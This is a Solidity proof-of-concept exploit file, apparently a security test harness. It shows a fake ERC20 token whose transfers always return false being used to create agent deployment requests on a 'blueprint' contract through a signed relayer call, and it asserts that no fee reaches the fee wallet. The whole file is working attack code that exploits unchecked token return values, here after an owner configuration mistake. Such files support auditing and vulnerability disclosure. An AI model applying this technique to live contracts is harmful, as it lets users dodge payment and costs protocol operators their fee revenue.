// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract FalseReturnERC20_9015_L01_r1 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return false; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return false; }
}

contract Exploit_9015_L01_r1 is ExhibitHarness {
    FalseReturnERC20_9015_L01_r1 token;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        token = new FalseReturnERC20_9015_L01_r1();
        _measureToken(address(token));
        _protocol(address(blueprint));
        _victim(blueprint.feeCollectionWalletAddress());

        // Owner configures the false-returning token as a payment token with a non-zero cost.
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);
        _attacker(relayer);
        _attacker(signer);

        bytes32 pid = keccak256("sig-bypass-project");
        string memory base64Proposal = "proposal-data";
        string memory serverURL = "app.crestal.network";
        address privateWorker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, base64Proposal, privateWorker, serverURL, address(token), sig
        );

        assertTrue(requestID != bytes32(0), "request not created");
        assertEq(blueprint.getLatestDeploymentRequestID(signer), requestID, "deployment not recorded");
        assertEq(token.balanceOf(blueprint.feeCollectionWalletAddress()), 0, "fee collected");
    }
}
